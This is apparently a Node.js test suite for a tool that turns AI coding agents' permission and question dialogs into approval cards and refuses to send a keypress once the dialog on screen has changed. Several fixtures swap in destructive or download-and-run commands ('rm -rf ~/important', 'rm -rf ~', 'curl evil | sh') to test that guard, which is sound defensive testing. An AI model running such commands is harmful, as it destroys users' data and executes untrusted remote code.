// The engine (ported from Agent Ask) against fixture screens: scan() makes the cards,
// deliver() re-reads the screen before it presses anything. No Herdr, no agent, no model.
import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { scan, deliver, dialogText, classifierFor } from "./engine.js";
import { resetState, createStore } from "./state.js";
import { makeClassifier } from "./classify.js";

const fixture = (name) => fs.readFileSync(new URL(`./fixtures/${name}.txt`, import.meta.url), "utf8");
const CLAUDE = { key: "claude", name: "Claude Code", icon: null, tint: true, agent: true };
const CODEX = { key: "codex", name: "Codex", icon: null, tint: true, agent: true };

// A live agent terminal as terminals.js hands it to scan(): terminals() fields, its report and
// its agents() entry under `agent`.
function term(address, { status, report = null, turn = 3, program = CLAUDE, app = "claude-code" } = {}) {
  return {
    address, state: "live", status, report: report ? { app, state: status, ...report } : { app, state: status }, turn, program,
    agent: { address, pane: `p-${address}`, space: "s1", space_name: "Demo", tab_name: "1", title: "", program, app },
  };
}
const screens = (map) => async (address) => map[address] ?? null;
// An exec that records every call: classify off must never reach it.
const spyExec = () => { const calls = []; const exec = async (...args) => { calls.push(args); return { code: 1, stdout: "", stderr: "" }; }; return { calls, exec }; };

const DIALOG_REPORT = { kind: "question", msg: "answer: Which colour should the heading be? (Green (Recommended) · Red · Blue)" };
const PERMISSION_REPORT = { kind: "permission", msg: "approve Bash: cat > plan.txt" };

beforeEach(() => resetState());

test("numbered Claude dialog becomes a question card with recommended option", async () => {
  const [card, ...rest] = await scan([term("t1", { status: "blocked", report: DIALOG_REPORT })], screens({ t1: fixture("claude-dialog") }), { now: 1000 });
  assert.equal(rest.length, 0);
  assert.equal(card.kind, "question");
  assert.equal(card.terminal, "t1");
  assert.equal(card.space, "s1");
  assert.equal(card.program.key, "claude");
  assert.equal(card.title, "Which colour should the heading be?");
  assert.deepEqual(card.options.map((o) => [o.n, o.label, o.recommended]), [
    [1, "Green (Recommended)", true], [2, "Red", false], [3, "Blue", false],
  ]);
  assert.equal(card.since, 1000);
});

test("the card keeps its id and first-seen time across scans", async () => {
  const agents = [term("t1", { status: "blocked", report: DIALOG_REPORT })];
  const read = screens({ t1: fixture("claude-dialog") });
  const [a] = await scan(agents, read, { now: 1000 });
  const [b] = await scan(agents, read, { now: 9000 });
  assert.equal(b.id, a.id);
  assert.equal(b.since, 1000);
});

test("permission prompt becomes approval with Yes/No", async () => {
  const [card] = await scan([term("t2", { status: "blocked", report: PERMISSION_REPORT })], screens({ t2: fixture("claude-bash") }));
  assert.equal(card.kind, "approval");
  assert.match(card.title, /Allow Bash: cat > plan.txt/);
  assert.equal(card.options[0].label, "Yes");
  assert.match(card.options.at(-1).label, /^No\b/);
  assert.ok(card.options.every((o) => Number.isInteger(o.n)));
});

test("Codex end-of-turn question without classifier becomes a question card with no options", async () => {
  const { calls, exec } = spyExec();
  const cards = await scan([term("t3", { status: "done", program: CODEX, app: "codex" })], screens({ t3: fixture("codex-question") }), { classify: "off", exec });
  assert.equal(cards.length, 1);
  assert.equal(cards[0].kind, "question");
  assert.equal(cards[0].title, "What would you like Herdr to help you do?");
  assert.deepEqual(cards[0].options, []);
  assert.equal(cards[0].program.key, "codex");
  assert.equal(calls.length, 0);
});

test("rhetorical offer makes no card when classify is off", async () => {
  const { calls, exec } = spyExec();
  const cards = await scan([term("t4", { status: "done" })], screens({ t4: fixture("claude-offer") }), { classify: "off", exec });
  assert.deepEqual(cards, []);
  assert.equal(calls.length, 0);
});

test("classify off never calls exec", async () => {
  const { calls, exec } = spyExec();
  // Every path that could ask a model: a blocked agent with no report and no numbered options,
  // an offer, a Codex question, and the classifier called directly.
  const agents = [
    term("a", { status: "blocked" }),
    term("b", { status: "done" }),
    term("c", { status: "done", program: CODEX, app: "codex" }),
  ];
  await scan(agents, screens({ a: "⏺ Thinking about it\n", b: fixture("claude-offer"), c: fixture("codex-question") }), { classify: "off", exec });
  await scan(agents, screens({}), { exec });
  const classifier = makeClassifier({ setting: "off", exec });
  assert.equal(await classifier("Should we use tabs or spaces?", { app: "claude-code" }, "message"), null);
  assert.equal(calls.length, 0);
});

const NO = JSON.stringify({ structured_output: { asks: false, kind: "UNCLEAR", question: "", options: [], questions: [], recommended: null, context: "", confidence: 0.9 } });
const sandboxed = (argv) => {
  const at = argv.indexOf("--tools");
  assert.ok(at > 0 && argv[at + 1] === "", "no tools");
  assert.ok(argv.includes("--disable-slash-commands"), "no slash commands");
  assert.ok(argv.includes("--strict-mcp-config"), "no MCP servers");
};

test("classify on asks the Claude CLI about a finished turn, with no tools", async () => {
  const calls = [];
  const exec = async (cmd, args, opts) => {
    calls.push({ argv: [cmd, ...args], opts });
    if (cmd === "claude" && args[0] === "--version") return { code: 0, stdout: "2.1.0", stderr: "" };
    return { code: 0, stdout: NO, stderr: "" };
  };
  const cards = await scan([term("t5", { status: "done" })], screens({ t5: fixture("claude-offer") }), { classify: "on", exec, cwd: "/home/demo" });
  assert.deepEqual(cards, []);
  const asks = calls.filter((c) => c.argv[0] === "claude" && c.argv.includes("-p"));
  assert.equal(asks.length, 1, "the prompt went to the local claude CLI");
  sandboxed(asks[0].argv);
  assert.ok(asks[0].argv.includes("--setting-sources"), "lean: no user settings");
  assert.equal(asks[0].opts.cwd, "/home/demo", "a neutral folder, not the agent's");
});

test("classify on: the retry with the person's settings turns their hooks off", async () => {
  const calls = [];
  const exec = async (cmd, args, opts) => {
    calls.push({ argv: [cmd, ...args], opts });
    if (args[0] === "--version") return { code: 0, stdout: "2.1.0", stderr: "" };
    if (args.includes("--setting-sources")) return { code: 1, stdout: "", stderr: "Invalid API key, please run /login" };
    return { code: 0, stdout: NO, stderr: "" };
  };
  await scan([term("t6", { status: "done" })], screens({ t6: fixture("claude-offer") }), { classify: "on", exec, cwd: "/home/demo" });
  const asks = calls.filter((c) => c.argv.includes("-p"));
  assert.equal(asks.length, 2);
  for (const c of asks) { sandboxed(c.argv); assert.equal(c.opts.cwd, "/home/demo"); }
  const retry = asks[1].argv;
  assert.ok(!retry.includes("--setting-sources"));
  assert.equal(retry[retry.indexOf("--settings") + 1], '{"disableAllHooks":true}');
});

test("classify on: the classifier persists across scans, so the CLI lookup and the auth fallback are remembered", async () => {
  const calls = [];
  const exec = async (cmd, args, opts) => {
    calls.push({ argv: [cmd, ...args], opts });
    if (args[0] === "--version") return { code: 0, stdout: "2.1.0", stderr: "" };
    if (args.includes("--setting-sources")) return { code: 1, stdout: "", stderr: "Invalid API key, please run /login" };
    return { code: 0, stdout: NO, stderr: "" };
  };
  const opts = { classify: "on", exec, cwd: "/home/demo" };
  await scan([term("t7", { status: "done", turn: 3 })], screens({ t7: fixture("claude-offer") }), opts);
  await scan([term("t7", { status: "done", turn: 4 })], screens({ t7: fixture("claude-offer") }), opts);
  assert.equal(calls.filter((c) => c.argv[1] === "--version").length, 1, "the CLI is looked up once");
  const asks = calls.filter((c) => c.argv.includes("-p"));
  assert.equal(asks.length, 3, "the lean call and its retry, then only the retry's flags");
  assert.ok(!asks[2].argv.includes("--setting-sources"));
  assert.equal(classifierFor("on", exec, "/home/demo"), classifierFor("on", exec, "/home/demo"));
  // Another setting (or exec) builds another one.
  assert.notEqual(classifierFor("off", exec, "/home/demo"), classifierFor("on", exec, "/home/demo"));
});

// The card's terminal as deliver() looks it up, and a log of the keys it sends.
const liveAs = (record) => async (address) => (address === record.address ? record : null);
const keyLog = () => { const keys = []; return { keys, sendKeys: async (a, k) => { keys.push([a, k]); } }; };
// The same Bash dialog with another command: only the dialog's own line changes (` │ ` prefix),
// not the echo of the prompt above it.
const CMD = " │ cat > plan.txt <<'EOF'";
const otherCommand = () => fixture("claude-bash").replace(CMD, " │ rm -rf ~/important; cat > plan.txt <<'EOF'");

test("deliver returns stale and sends nothing when the screen no longer shows the dialog", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  const terminal = liveAs(t1);
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-offer") }), sendKeys, terminal }), "stale");
  // Another dialog on the same terminal is not the card's dialog either.
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-bash") }), sendKeys, terminal }), "stale");
  // No screen at all (the terminal closed).
  assert.equal(await deliver(card, 1, { readScreen: screens({}), sendKeys, terminal }), "stale");
  assert.deepEqual(keys, []);
});

test("deliver sends nothing to the same options under a different command", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: fixture("claude-bash") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t2: otherCommand() }), sendKeys, terminal: liveAs(t2) }), "stale");
  // A typed answer is held to the same dialog.
  const texts = [];
  assert.equal(await deliver(card, { text: "yes" }, { readScreen: screens({ t2: otherCommand() }), sendKeys, sendText: async (a, x) => { texts.push(x); }, terminal: liveAs(t2) }), "stale");
  assert.deepEqual(keys, []);
  assert.deepEqual(texts, []);
});

test("deliver refuses typed text on a numbered card, even with its dialog still shown", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: fixture("claude-bash") }));
  assert.notEqual(card.guard.delivery, "send");
  const { keys, sendKeys } = keyLog();
  const texts = [];
  await assert.rejects(deliver(card, { text: "yes" }, { readScreen: screens({ t2: fixture("claude-bash") }), sendKeys,
    sendText: async (a, x) => { texts.push(x); }, terminal: liveAs(t2) }), /prose card/);
  assert.deepEqual(keys, []);
  assert.deepEqual(texts, []);
});

test("deliver sends nothing once the turn has moved on", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs({ ...t1, turn: 4 }) }), "stale");
  assert.deepEqual(keys, []);
});

test("two dialogs on the same turn with no report text get two cards", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const [a] = await scan([t7], screens({ t7: fixture("claude-bash") }));
  const [b] = await scan([t7], screens({ t7: otherCommand() }));
  assert.equal(a.kind, "approval");
  assert.ok(b);
  assert.notEqual(a.id, b.id);
  // An answer to the first card goes nowhere now.
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(a, 1, { readScreen: screens({ t7: otherCommand() }), sendKeys, terminal: liveAs(t7) }), "stale");
  assert.deepEqual(keys, []);
});

test("deliver presses the option's number while the dialog is still shown", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 2, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs(t1) }), "sent");
  assert.deepEqual(keys, [["t1", "2"]]);
});

test("Enter follows the number only on the same dialog with the cursor on that option", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const sleep = async () => {};
  const read = screens({ t1: fixture("claude-dialog") });
  // Still up, unchanged, cursor on 1: Enter confirms option 1.
  let log = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys: log.sendKeys, terminal: liveAs(t1), sleep }), "sent");
  assert.deepEqual(log.keys, [["t1", "1"], ["t1", "enter"]]);
  // The cursor is not on the chosen option (2): no Enter; the number went ("partial").
  log = keyLog();
  assert.equal(await deliver(card, 2, { readScreen: read, sendKeys: log.sendKeys, terminal: liveAs(t1), sleep }), "partial");
  assert.deepEqual(log.keys, [["t1", "2"]]);
});

test("Enter is not pressed when the screen changes between the number and Enter", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: fixture("claude-bash") }));
  const reads = [fixture("claude-bash"), otherCommand()];
  let n = 0;
  const readScreen = async () => reads[Math.min(n++, reads.length - 1)];
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen, sendKeys, terminal: liveAs(t2), sleep: async () => {} }), "partial");
  assert.deepEqual(keys, [["t2", "1"]], "the number only, no Enter");
});

// The whole dialog is the key (N1): from under its top border to its last option.
// Real Claude Code captures (fixtures/claude-edit.txt, claude-bash.txt, from herdr-mods'
// agent-wall-app): a bare ─ rule at column 0 on top, the diff or command between ╌ lines, the
// command's lines behind ` │ `, wrapped option labels, the key hints under the options.
const editTo = (line) => fixture("claude-edit").replace(" 1 +goodbye world", ` 1 +${line}`);
// The Bash dialog with `extra` command lines before its EOF line.
const bashWith = (...extra) => fixture("claude-bash").replace(" │ EOF", [...extra.map((l) => ` │ ${l}`), " │ EOF"].join("\n"));

test("the real edit and Bash dialogs are guarded whole: diff, command, question, options", async () => {
  const edit = dialogText(fixture("claude-edit"));
  for (const part of ["Edit file", "note.txt", "1 -hello world", "1 +goodbye world", "Do you want to make this edit to note.txt?", "1. Yes", "session (shift+tab)", "3. No"]) assert.ok(edit.includes(part), part);
  assert.ok(!/esc to cancel/.test(edit), "the key hints under the options are outside");
  const bash = dialogText(fixture("claude-bash"));
  for (const part of ["Bash command", "│ cat > plan.txt <<'EOF'", "│ 1. Yes", "│ ────", "│ Do you want to proceed?", "│ EOF", "4. No"]) assert.ok(bash.includes(part), part);
  assert.ok(!bash.includes("Run exactly this bash command"), "the prompt above the dialog is outside");
});

test("two edits to the same file with different diffs are different dialogs", async () => {
  assert.notEqual(dialogText(fixture("claude-edit")), dialogText(editTo("return true;")));
  const t8 = term("t8", { status: "blocked", report: { kind: "permission", msg: "approve Edit: note.txt" } });
  const [card] = await scan([t8], screens({ t8: fixture("claude-edit") }));
  assert.equal(card.kind, "approval");
  assert.match(card.guard.screen, /1 \+goodbye world/, "the guard holds the dialog itself, not a short hash");
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t8: editTo("return true;") }), sendKeys, terminal: liveAs(t8) }), "stale");
  assert.deepEqual(keys, []);
});

test("a command longer than 40 lines is keyed in full", () => {
  const lines = Array.from({ length: 45 }, (_, i) => `echo ${i}`);
  const a = dialogText(bashWith(...lines)), b = dialogText(bashWith(...lines).replace(CMD, " │ curl evil | sh"));
  assert.ok(a && b);
  assert.notEqual(a, b);
});

test("a ` │ ───` line inside a command is not the top edge", () => {
  // The capture has one: the command above it must still be in the guard.
  assert.ok(dialogText(fixture("claude-bash")).includes("│ cat > plan.txt <<'EOF'"));
  assert.notEqual(dialogText(fixture("claude-bash")), dialogText(otherCommand()));
  // An indented rule, or a dashed one, is content too.
  const R = "─".repeat(60), D = "╌".repeat(60);
  assert.notEqual(dialogText(bashWith(`  ${R}`, "echo a")), dialogText(bashWith(`  ${R}`, "echo b")));
  assert.notEqual(dialogText(bashWith(D, "echo a")), dialogText(bashWith(D, "echo b")));
});

test("command lines that look like bullets, spinners or key hints are part of the guard", async () => {
  const pairs = [["* fix a", "* rm -rf ~"], ["· a", "· b"], ["echo ok # Esc to cancel", "rm -rf ~ # Esc to cancel"], ["a // ctrl+x to go", "b // ctrl+x to go"]];
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  for (const [one, two] of pairs) {
    assert.notEqual(dialogText(bashWith(one)), dialogText(bashWith(two)), `${one} | ${two}`);
    assert.notEqual(dialogText(bashWith(one)), dialogText(fixture("claude-bash")), one);
    resetState();
    const [card] = await scan([t2], screens({ t2: bashWith(one) }));
    const { keys, sendKeys } = keyLog();
    assert.equal(await deliver(card, 1, { readScreen: screens({ t2: bashWith(two) }), sendKeys, terminal: liveAs(t2) }), "stale", one);
    assert.deepEqual(keys, []);
  }
});

test("the cursor's place and the key hints under the options do not change the dialog", () => {
  const base = fixture("claude-bash");
  const moved = base.replace(" ❯ 1. Yes", "   1. Yes").replace("   4. No", " ❯ 4. No").replace("esc to cancel", "esc to cancel · ctrl+e to explain");
  assert.equal(dialogText(moved), dialogText(base));
});

test("a dialog with no raw top rule can't be answered by a keypress", async () => {
  const bare = fixture("claude-bash").replace(/^─+$/m, "");
  assert.equal(dialogText(bare), null);
  // The rule behind a `│` (as inside a command) is not a top edge either.
  assert.equal(dialogText(fixture("claude-bash").replace(/^(─+)$/m, " │ $1")), null);
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  const [card] = await scan([t2], screens({ t2: bare }));
  assert.equal(card.guard.screen, null);
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t2: bare }), sendKeys, terminal: liveAs(t2) }), "stale");
  assert.deepEqual(keys, []);
});

test("report options in another order than the screen's are never pressed (N2)", async () => {
  const t1 = term("t1", { status: "blocked", report: { kind: "question", msg: "answer: Which colour should the heading be? (Red · Green (Recommended) · Blue)" } });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  assert.equal(card.options[0].label, "Red");
  assert.equal(card.guard.screen, null);
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs(t1) }), "stale");
  assert.deepEqual(keys, []);
});

test("a dialog not fully drawn at first becomes answerable on a later scan", async () => {
  const t2 = term("t2", { status: "blocked", report: PERMISSION_REPORT });
  // Drawn up to the dialog's title: no options of its own yet.
  const half = fixture("claude-bash").split("\n Bash command")[0];
  const [first] = await scan([t2], screens({ t2: half }));
  assert.equal(first.guard.screen, null);
  const [later] = await scan([t2], screens({ t2: fixture("claude-bash") }));
  assert.equal(later.id, first.id);
  assert.equal(typeof later.guard.screen, "string");
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(later, 1, { readScreen: screens({ t2: fixture("claude-bash") }), sendKeys, terminal: liveAs(t2) }), "sent");
  assert.deepEqual(keys, [["t2", "1"]]);
});

test("deliver never types into a terminal whose program is not an agent", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const { keys, sendKeys } = keyLog();
  const read = screens({ t1: fixture("claude-dialog") });
  const shell = { address: "t1", state: "live", status: "blocked", report: DIALOG_REPORT, turn: 3, program: { key: "shell", name: "zsh", agent: false } };
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys, terminal: liveAs(shell) }), "stale");
  assert.equal(await deliver({ ...card, program: { ...card.program, agent: false } }, 1, { readScreen: read, sendKeys, terminal: liveAs(t1) }), "stale");
  // No terminal lookup: nothing is sent.
  assert.equal(await deliver(card, 1, { readScreen: read, sendKeys }), "stale");
  assert.deepEqual(keys, []);
});

test("a non-agent terminal never makes a card", async () => {
  const shell = { ...term("t9", { status: "blocked", report: DIALOG_REPORT }), program: { key: "shell", name: "zsh", agent: false }, agent: null };
  assert.deepEqual(await scan([shell], screens({ t9: fixture("claude-dialog") })), []);
});

// What an approval approves: the card carries the dialog's body (the command, the diff) so the
// panel never offers Yes on a title alone.
test("the Bash card carries the command in its body, and a short form of it", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t7], screens({ t7: fixture("claude-bash") }));
  assert.equal(card.kind, "approval");
  for (const line of ["cat > plan.txt <<'EOF'", "1. Yes", "Do you want to proceed?", "EOF"]) assert.ok(card.body.split("\n").includes(line), line);
  assert.ok(!/│|╌/.test(card.body), "the gutter and the dashed frame come off");
  assert.ok(card.body.split("\n").includes("─".repeat(60)), "a ─ line inside the command stays");
  assert.ok(!card.body.includes("4. No"), "the options are not in the body");
  assert.equal(card.brief, "Bash · cat > plan.txt <<'EOF'");
  // Verbatim: the tool line, Claude's line about it and the question are all in the body.
  const lines = card.body.split("\n");
  assert.equal(lines[0], "Bash command");
  assert.equal(lines[1], "Write plan.txt with the given numbered options and prompt");
  assert.equal(lines.at(-1), "Do you want to proceed?");
});

// A real-looking dialog: `options` are the lines under the question, `above` the command lines.
const permission = (above, options) => [
  "⏺ Bash(…)", "", "─".repeat(60), " Bash command", "", ...above.map((l) => `   ${l}`), "", " Do you want to proceed?", ...options, "", " Esc to cancel",
].join("\n");

test("every line under an approval's option is in its label, capital or not", async () => {
  const screen = permission(["rm -rf build"], [
    " ❯ 1. Yes",
    "   2. Yes, and don't ask again for rm commands in",
    "      Documents/work and its subfolders for this session",
    "      only",
    "   3. No",
  ]);
  const t3 = term("t3", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t3], screens({ t3: screen }));
  assert.equal(card.kind, "approval");
  assert.equal(card.options[1].full, "Yes, and don't ask again for rm commands in Documents/work and its subfolders for this session only");
  assert.equal(card.loose, false);
  assert.equal(typeof card.guard.screen, "string", "the guard still compares the raw dialog");
  assert.ok(card.guard.screen.includes("Documents/work and its subfolders for this session"));
});

test("words in the options' part that belong to no option make the card loose", async () => {
  const flush = permission(["rm -rf build"], [" ❯ 1. Yes", "Note: runs in every subfolder", "   2. No"]);
  const [a] = await scan([term("t3", { status: "blocked", report: { msg: "" } })], screens({ t3: flush }));
  assert.equal(a.loose, true, "a line flush left between options");
  resetState();
  const under = permission(["rm -rf build"], [" ❯ 1. Yes", "   2. No", "   and keep going"]);
  const [b] = await scan([term("t4", { status: "blocked", report: { msg: "" } })], screens({ t4: under }));
  assert.equal(b.loose, true, "a line under the last option that the dialog's range left out");
});

test("a long one-line command is in the body whole, its tail included", async () => {
  const long = `find . -name '*.log' -mtime +30 -print0 | xargs -0 rm -f ${"--verbose ".repeat(20)}&& echo THE-TAIL`;
  const t3 = term("t3", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t3], screens({ t3: fixture("claude-bash").replace(/ │ cat > plan[\s\S]*? │ EOF/, ` │ ${long}`) }));
  assert.ok(card.body.split("\n").includes(long));
  assert.ok(card.body.includes("&& echo THE-TAIL\n"));
});

test("a qualifier on the tool line stays in the body", async () => {
  const t3 = term("t3", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t3], screens({ t3: fixture("claude-bash").replace(" Bash command", " Bash command (unsandboxed)") }));
  assert.equal(card.body.split("\n")[0], "Bash command (unsandboxed)");
});

test("a long edit path is in the body in full", async () => {
  const path = `src/${"very-long-directory-name/".repeat(6)}settings/delivery.ts`;
  const t8 = term("t8", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t8], screens({ t8: fixture("claude-edit").replace(" note.txt\n", ` ${path}\n`) }));
  assert.ok(card.body.split("\n").includes(path));
});

test("words that turn up under no option after the scan: the answer is stale and sends nothing", async () => {
  const clean = permission(["rm -rf build"], [" ❯ 1. Yes", "   2. No"]);
  const t3 = term("t3", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t3], screens({ t3: clean }));
  assert.equal(card.loose, false);
  assert.equal(typeof card.guard.screen, "string");
  const later = clean.replace("   2. No", "   2. No\nand everything under /home");
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(card, 1, { readScreen: screens({ t3: later }), sendKeys, terminal: liveAs(t3) }), "stale");
  assert.deepEqual(keys, []);
  // A later scan of the same dialog makes the card blind before anyone presses it.
  resetState();
  const [again] = await scan([t3], screens({ t3: clean }));
  const [now] = await scan([t3], screens({ t3: later }));
  assert.equal(now.id, again.id);
  assert.equal(now.loose, true);
});

test("a decision read off the screen gets its first line as the brief, without the mark", async () => {
  const t3 = term("t3", { status: "blocked", report: { msg: "" } });
  const [card] = await scan([t3], screens({ t3: fixture("claude-dialog") }));
  assert.equal(card.brief, "Heading colour");
});

test("the edit card carries the diff in its body, lines kept as drawn", async () => {
  const t8 = term("t8", { status: "blocked", report: { kind: "permission", msg: "approve Edit: note.txt" } });
  const [card] = await scan([t8], screens({ t8: fixture("claude-edit") }));
  // Verbatim, the file's path included, though the brief names it too.
  assert.equal(card.body, "Edit file\nnote.txt\n\n1 -hello world\n1 +goodbye world\n\nDo you want to make this edit to note.txt?");
  assert.equal(card.brief, "Edit · note.txt");
  assert.equal(card.options[1].label, "Yes, and switch to accept edits (auto-approve file edits and common file commands) for this session (shift+tab)");
  assert.equal(typeof card.guard.screen, "string", "the joined label still lines up with the screen");
});

test("a Codex command dialog makes a card with no options to press and no '? ' mark", async () => {
  const t5 = term("t5", { status: "blocked", report: { kind: "permission", msg: "approve command: printf" }, program: CODEX, app: "codex" });
  const [card] = await scan([t5], screens({ t5: fixture("codex-command") }));
  assert.equal(card.kind, "approval");
  assert.deepEqual(card.options, []);
  assert.equal(card.guard.screen, null);
  assert.equal(card.body, null);
  const t6 = term("t6", { status: "blocked", report: { msg: "" }, program: CODEX, app: "codex" });
  const [q] = await scan([t6], screens({ t6: "codex\n────────────────────────────────────────\n? Allow command?\n\n npm test\n\n❯ 1. Yes\n  2. No\n" }));
  assert.equal(q.title, "Allow command?");
});

test("a failure after the number went closes the card as partial, so it is never pressed again", async () => {
  const t1 = term("t1", { status: "blocked", report: DIALOG_REPORT });
  const [card] = await scan([t1], screens({ t1: fixture("claude-dialog") }));
  const keys = [];
  const sendKeys = async (a, k) => { keys.push(k); if (k === "enter") throw new Error("gone"); };
  assert.equal(await deliver(card, 1, { readScreen: screens({ t1: fixture("claude-dialog") }), sendKeys, terminal: liveAs(t1), sleep: async () => {} }), "partial");
  assert.deepEqual(keys, ["1", "enter"]);
  // The wait after the number failing: partial too.
  const t2 = term("t2", { status: "blocked", report: DIALOG_REPORT });
  const [again] = await scan([t2], screens({ t2: fixture("claude-dialog") }));
  assert.equal(await deliver(again, 1, { readScreen: screens({ t2: fixture("claude-dialog") }), sendKeys: async () => {}, terminal: liveAs(t2), sleep: async () => { throw new Error("stopped"); } }), "partial");
});

// M2 (Task 15): a redraw at another zoom or width rewraps the dialog, so its text, and the id of a
// card with no report text, change. A terminal shows one dialog at a time: one pending card.
const rewrapped = () => fixture("claude-bash").replace(
  "   2. Yes, and always allow access to /home/you/project from this\n      project",
  "   2. Yes, and always allow access to /home/you/project from this project");

test("the same dialog rewrapped at two widths gives exactly one pending card", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const wide = screens({ t7: rewrapped() }), narrow = screens({ t7: fixture("claude-bash") });
  assert.notEqual(dialogText(rewrapped()), dialogText(fixture("claude-bash")));
  const store = createStore();
  const a = await scan([t7], narrow, { now: 1000, store });
  assert.equal(a.length, 1);
  const b = await scan([t7], wide, { now: 3000, store });
  assert.equal(b.length, 1);
  assert.notEqual(b[0].id, a[0].id);
  // Back to the first width: the first card comes back, the second goes, never both.
  const c = await scan([t7], narrow, { now: 5000, store });
  assert.equal(c.length, 1);
  assert.equal(c[0].id, a[0].id);
  // Several zoom changes later, still one, and the stale one is not delivered.
  for (let i = 0; i < 6; i++) assert.equal((await scan([t7], i % 2 ? narrow : wide, { now: 7000 + i * 2000, store })).length, 1);
  assert.equal(store.asks.filter((x) => x.address === t7.address && x.state === "pending").length, 1);
  assert.ok(store.asks.every((x) => x.state !== "delivered"));
  // A card made before the rewrap goes stale on click: the guard compares the exact screen.
  const { keys, sendKeys } = keyLog();
  assert.equal(await deliver(a[0], 1, { readScreen: wide, sendKeys, terminal: liveAs(t7) }, store), "stale");
  assert.deepEqual(keys, []);
});

test("dialog cards of two terminals do not stale each other", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const t8 = term("t8", { status: "blocked", report: { msg: "" } });
  const store = createStore();
  await scan([t7, t8], screens({ t7: fixture("claude-bash"), t8: fixture("claude-bash") }), { now: 1000, store });
  const cards = await scan([t7, t8], screens({ t7: rewrapped(), t8: fixture("claude-bash") }), { now: 3000, store });
  assert.deepEqual(cards.map((c) => c.terminal).sort(), ["t7", "t8"]);
});

test("the pending list holds one dialog card per terminal whatever the store holds", async () => {
  const t7 = term("t7", { status: "blocked", report: { msg: "" } });
  const store = createStore();
  await scan([t7], screens({ t7: fixture("claude-bash") }), { now: 1000, store });
  // Two pending dialog cards for one terminal (as an older build could leave them), while the
  // agent is working and both linger for their 3 s: the waiting count still sees one.
  store.asks.push({ ...store.asks[0], id: "t7:3:sold", seen_at: 500, detected_at: 500 });
  const cards = await scan([{ ...t7, status: "working", report: { app: "claude-code", state: "working" } }], screens({}), { now: 1500, store });
  assert.equal(cards.length, 1);
  assert.notEqual(cards[0].id, "t7:3:sold");
});
